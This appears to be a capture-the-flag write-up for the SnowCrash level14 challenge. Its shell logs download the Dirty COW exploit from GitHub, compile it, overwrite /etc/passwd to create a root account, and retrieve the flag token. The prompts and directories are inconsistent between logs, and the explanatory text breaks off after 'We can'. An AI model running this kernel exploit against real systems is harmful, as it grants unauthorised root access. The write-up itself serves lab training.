# Abstract

```shell
level14@SnowCrash:~$ cd /tmp
level14@SnowCrash:/tmp$ wget --no-check-certificate https://raw.githubusercontent.com/firefart/dirtycow/master/dirty.c
[...]
level14@SnowCrash:/tmp$ gcc -pthread dirty.c -o dirty -lcrypt
level14@SnowCrash:/tmp$ ./dirty password
[...]
level14@SnowCrash:/tmp/dir$ su firefart
firefart@SnowCrash:~# su flag14
Congratulation. Type getflag to get the key and send it to me the owner of this livecd :)
flag14@SnowCrash:~$ getflag
Check flag.Here is your token : 7QiHafiNa3HVozsaXkawuYrTstxbpABHD8CPnHJ
```

***

# Steps

```shell
level00@SnowCrash:/tmp/hi$ wget --no-check-certificate https://raw.githubusercontent.com/firefart/dirtycow/master/dirty.c
--2022-12-29 18:47:38--  https://raw.githubusercontent.com/firefart/dirtycow/master/dirty.c
Resolving raw.githubusercontent.com (raw.githubusercontent.com)... 2606:50c0:8002::154, 2606:50c0:8001::154, 2606:50c0:8000::154, ...
Connecting to raw.githubusercontent.com (raw.githubusercontent.com)|2606:50c0:8002::154|:443... connected.
WARNING: no certificate subject alternative name matches
	requested host name `raw.githubusercontent.com'.
HTTP request sent, awaiting response... 200 OK
Length: 4815 (4.7K) [text/plain]
Saving to: `dirty.c'

100%[=====================================================================================================>] 4,815       --.-K/s   in 0s

2022-12-29 18:47:38 (40.2 MB/s) - `dirty.c' saved [4815/4815]
level00@SnowCrash:/tmp/dir$ gcc -pthread dirty.c -o dirty -lcrypt
level00@SnowCrash:/tmp/dir$ ./dirty password
/etc/passwd successfully backed up to /tmp/passwd.bak
Please enter the new password: password
Complete line:
firefart:fiiAoDUbl76k6:0:0:pwned:/root:/bin/bash

mmap: b7fda000
^C
level00@SnowCrash:/tmp/dir$ su firefart
firefart@SnowCrash:~# su flag14
Congratulation. Type getflag to get the key and send it to me the owner of this livecd :)
flag14@SnowCrash:~$ getflag
Check flag.Here is your token : 7QiHafiNa3HVozsaXkawuYrTstxbpABHD8CPnHJ
Password:
```

## Initial indications

```shell
level14@SnowCrash:~$ ls -l
total 0
```

```shell
level14@SnowCrash:~$ find / -user flag14 -print 2>/dev/null
level14@SnowCrash:~$
```

## Dirty cow exploit

We can 
***

# Sources

[1] [https://en.wikipedia.org/wiki/Dirty_COW](https://en.wikipedia.org/wiki/Dirty_COW)

[2] [https://www.youtube.com/watch?v=Lj2YRCXCBv8](https://www.youtube.com/watch?v=Lj2YRCXCBv8)

[3] [https://github.com/firefart/dirtycow](https://github.com/firefart/dirtycow)

***

# Appendix